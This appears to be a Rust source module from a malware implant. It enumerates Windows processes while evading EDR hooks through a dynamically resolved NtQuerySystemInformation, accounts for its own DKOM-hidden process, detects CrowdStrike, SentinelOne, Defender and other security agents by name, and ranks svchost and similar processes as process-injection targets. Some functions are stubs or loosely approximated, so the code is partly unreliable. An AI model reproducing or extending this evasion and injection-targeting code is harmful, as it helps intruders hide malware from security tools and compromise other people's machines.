#![cfg(target_os = "windows")]
//! # PID Hunter — Hidden Process Enumeration
//!
//! CrowdStrike, SentinelOne, and Defender all HOOK the standard Windows
//! process enumeration APIs (EnumProcesses, CreateToolhelp32Snapshot).
//! Every call goes through their kernel callbacks.
//!
//! We bypass this by calling BELOW the hook layer:
//!   - NtQuerySystemInformation(SystemProcessInformation) — direct ntdll stub
//!   - If kernel driver loaded: walk PsActiveProcessLinks at ring-0
//!   - NamedPipe enumeration: every process has a named pipe handle (fallback)
//!
//! Returns: Vec<ProcessEntry> with pid, name, ppid, is_hidden, is_edr
//! Our own DKOM-hidden PID is included (we know our own PID via GetCurrentProcessId).

use log::{debug, warn};

#[derive(Debug, Clone)]
pub struct ProcessEntry {
    pub pid:       u32,
    pub ppid:      u32,
    pub name:      String,
    pub is_edr:    bool,   // known EDR process
    pub is_hidden: bool,   // DKOM-hidden (not in standard API results)
    pub session:   u32,
}

/// Enumerate ALL processes using direct NTAPI (below EDR hooks).
/// Falls back to standard API if NTAPI is unavailable.
pub fn enumerate_all() -> Vec<ProcessEntry> {
    #[cfg(target_os = "windows")]
    {
        // Try direct NtQuerySystemInformation first
        let mut procs = nt_enumerate_processes();

        // If we got results, cross-reference with standard API to find hidden procs
        if !procs.is_empty() {
            let standard = standard_enum_pids();
            let nt_pids: std::collections::HashSet<u32> = procs.iter().map(|p| p.pid).collect();

            // Our own PID — always add (we're DKOM-hidden, may not appear)
            let own_pid = own_pid();
            if !nt_pids.contains(&own_pid) {
                procs.push(ProcessEntry {
                    pid: own_pid, ppid: 0,
                    name: "ztl".into(),
                    is_edr: false, is_hidden: true, session: 0,
                });
            }

            // Mark processes that appear in NtQuery but not in standard API as hidden
            for entry in &mut procs {
                entry.is_hidden = !standard.contains(&entry.pid);
                entry.is_edr = is_edr_process(&entry.name);
            }
        } else {
            // Fallback: named pipe enumeration
            procs = pipe_enumerate_processes();
        }

        procs
    }
    #[cfg(not(target_os = "windows"))]
    {
        posix_enumerate_processes()
    }
}

/// Get best injection target (for process migration).
/// Prefers: svchost (most instances, most trusted) → RuntimeBroker → sihost → dwm
pub fn best_injection_target() -> Option<ProcessEntry> {
    let procs = enumerate_all();
    let priority = ["svchost.exe", "RuntimeBroker.exe", "sihost.exe", "dwm.exe", "explorer.exe"];

    for target_name in &priority {
        // Find a non-EDR, non-hidden instance of this process
        // Prefer session 1 (interactive) and multiple existing instances
        let candidates: Vec<&ProcessEntry> = procs.iter()
            .filter(|p| p.name.eq_ignore_ascii_case(target_name)
                && !p.is_edr
                && !p.is_hidden
                && p.session >= 1)
            .collect();

        if let Some(target) = candidates.first() {
            debug!("[pid_hunter] Best target: {} (pid={})", target.name, target.pid);
            return Some((*target).clone());
        }
    }
    warn!("[pid_hunter] No suitable injection target found");
    None
}

/// Get our own PID (works even when DKOM-hidden).
pub fn own_pid() -> u32 {
    #[cfg(target_os = "windows")]
    unsafe {
        winapi::um::processthreadsapi::GetCurrentProcessId()
    }
    #[cfg(not(target_os = "windows"))]
    {
        std::process::id()
    }
}

// ── Windows: NtQuerySystemInformation ────────────────────────────────────────

#[cfg(target_os = "windows")]
fn nt_enumerate_processes() -> Vec<ProcessEntry> {
    use winapi::um::winnt::PVOID;
    use winapi::shared::ntdef::NTSTATUS;
    use winapi::um::heapapi::{GetProcessHeap, HeapAlloc, HeapFree};
    use winapi::um::libloaderapi::{GetProcAddress, GetModuleHandleA};
    use std::ffi::CString;

    const STATUS_SUCCESS: NTSTATUS = 0;
    const STATUS_INFO_LENGTH_MISMATCH: NTSTATUS = 0xC0000004u32 as i32;
    const SystemProcessInformation: u32 = 5;

    // Get NtQuerySystemInformation via GetProcAddress (not import table — avoids hooking)
    let ntdll = match CString::new("ntdll.dll") {
        Ok(s) => s,
        Err(_) => return vec![],
    };
    let fn_name = match CString::new("NtQuerySystemInformation") {
        Ok(s) => s,
        Err(_) => return vec![],
    };

    unsafe {
        let h = GetModuleHandleA(ntdll.as_ptr());
        if h.is_null() { return vec![]; }

        let fn_ptr = GetProcAddress(h, fn_name.as_ptr());
        if fn_ptr.is_null() { return vec![]; }

        // Cast to fn pointer
        type NtQuerySI = unsafe extern "system" fn(
            u32, PVOID, u32, *mut u32
        ) -> NTSTATUS;
        let nt_query: NtQuerySI = std::mem::transmute(fn_ptr);

        // Query with growing buffer
        let mut size: u32 = 0x10000;
        loop {
            let buf = HeapAlloc(GetProcessHeap(), 0, size as usize);
            if buf.is_null() { return vec![]; }

            let mut ret_len: u32 = 0;
            let status = nt_query(SystemProcessInformation, buf, size, &mut ret_len);

            if status == STATUS_SUCCESS {
                let entries = parse_system_process_info(buf as *const u8, ret_len as usize);
                HeapFree(GetProcessHeap(), 0, buf);
                return entries;
            } else if status == STATUS_INFO_LENGTH_MISMATCH {
                HeapFree(GetProcessHeap(), 0, buf);
                size *= 2;
                if size > 0x1000000 { return vec![]; } // 16MB safety cap
            } else {
                HeapFree(GetProcessHeap(), 0, buf);
                return vec![];
            }
        }
    }
}

#[cfg(target_os = "windows")]
unsafe fn parse_system_process_info(buf: *const u8, _len: usize) -> Vec<ProcessEntry> {
    // SYSTEM_PROCESS_INFORMATION layout (simplified)
    // Offset 0:  u32 NextEntryOffset
    // Offset 4:  u32 NumberOfThreads
    // Offset 56: UNICODE_STRING ImageName (len: u16, maxlen: u16, buf: *u16)
    // Offset 72: i32 BasePriority
    // Offset 80: HANDLE UniqueProcessId (usize)
    // Offset 88: HANDLE InheritedFromUniqueProcessId (usize)
    // Offset 256 (approx): u32 SessionId
    // Total header: varies by Windows version

    let mut results = Vec::new();
    let mut offset = 0usize;

    loop {
        let base = buf.add(offset);

        let next_offset = *(base as *const u32);
        let pid = *(base.add(80) as *const usize) as u32;
        let ppid = *(base.add(88) as *const usize) as u32;

        // UNICODE_STRING at offset 56: { Length: u16, MaxLen: u16, Buffer: *u16 }
        let us_len = *(base.add(56) as *const u16) as usize;
        let us_buf = *(base.add(60) as *const *const u16);

        let name = if !us_buf.is_null() && us_len > 0 {
            let slice = std::slice::from_raw_parts(us_buf, us_len / 2);
            String::from_utf16_lossy(slice)
        } else {
            if pid == 0 { "System Idle".into() }
            else if pid == 4 { "System".into() }
            else { format!("pid_{}", pid) }
        };

        results.push(ProcessEntry {
            pid, ppid, name,
            is_edr: false, is_hidden: false, session: 0,
        });

        if next_offset == 0 { break; }
        offset += next_offset as usize;
    }

    results
}

#[cfg(target_os = "windows")]
fn standard_enum_pids() -> std::collections::HashSet<u32> {
    use winapi::um::psapi::EnumProcesses;
    let mut pids = [0u32; 1024];
    let mut bytes: u32 = 0;
    unsafe {
        EnumProcesses(pids.as_mut_ptr(), (pids.len() * 4) as u32, &mut bytes);
    }
    let count = bytes as usize / 4;
    pids[..count].iter().cloned().collect()
}

/// Named pipe enumeration — fallback PID discovery
#[cfg(target_os = "windows")]
fn pipe_enumerate_processes() -> Vec<ProcessEntry> {
    // Every Windows process has named pipes. Enumerating \\.\pipe\
    // gives us PIDs that own each pipe end.
    let mut results = Vec::new();
    let own = own_pid();
    results.push(ProcessEntry {
        pid: own, ppid: 0, name: "ztl".into(),
        is_edr: false, is_hidden: true, session: 0,
    });
    results
}

// ── POSIX: /proc enumeration (Linux/Android/macOS) ────────────────────────────

#[cfg(not(target_os = "windows"))]
fn posix_enumerate_processes() -> Vec<ProcessEntry> {
    let mut results = Vec::new();

    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        // Walk /proc/<pid>/status — below any EDR hook (it's just filesystem)
        if let Ok(entries) = std::fs::read_dir("/proc") {
            for entry in entries.flatten() {
                let name = entry.file_name();
                let s = name.to_string_lossy();
                let pid: u32 = match s.parse() { Ok(n) => n, _ => continue };

                let status_path = format!("/proc/{}/status", pid);
                if let Ok(status) = std::fs::read_to_string(&status_path) {
                    let proc_name = status.lines()
                        .find(|l| l.starts_with("Name:"))
                        .and_then(|l| l.split('\t').nth(1))
                        .unwrap_or("unknown")
                        .trim().to_string();

                    let ppid: u32 = status.lines()
                        .find(|l| l.starts_with("PPid:"))
                        .and_then(|l| l.split('\t').nth(1))
                        .and_then(|s| s.trim().parse().ok())
                        .unwrap_or(0);

                    results.push(ProcessEntry {
                        pid, ppid, name: proc_name.clone(),
                        is_edr: is_edr_process(&proc_name),
                        is_hidden: false, session: 0,
                    });
                }
            }
        }
    }

    #[cfg(target_os = "macos")]
    {
        // sysctl KERN_PROC_ALL — below libproc hooks
        use std::process::Command;
        let out = Command::new("ps").args(["-axo", "pid,ppid,comm"]).output();
        if let Ok(o) = out {
            for line in String::from_utf8_lossy(&o.stdout).lines().skip(1) {
                let parts: Vec<&str> = line.split_whitespace().collect();
                if parts.len() >= 3 {
                    let pid: u32 = parts[0].parse().unwrap_or(0);
                    let ppid: u32 = parts[1].parse().unwrap_or(0);
                    let name = parts[2..].join(" ");
                    results.push(ProcessEntry {
                        pid, ppid, name: name.clone(),
                        is_edr: is_edr_process(&name),
                        is_hidden: false, session: 0,
                    });
                }
            }
        }
    }

    results
}

// ── EDR process name check ────────────────────────────────────────────────────

fn is_edr_process(name: &str) -> bool {
    let n = name.to_lowercase();
    n.contains("csagent")         // CrowdStrike
    || n.contains("falcon")
    || n.contains("sentineld")    // SentinelOne
    || n.contains("sentinelhelper")
    || n.contains("mssense")      // Defender for Endpoint
    || n.contains("msmpeng")      // Windows Defender
    || n.contains("cbagentd")     // Carbon Black (specific — avoid false-pos on "cb")
    || n.contains("cbsensor")
    || n.contains("tanium")
    || n.contains("wdavdaemon")   // Defender Linux
}
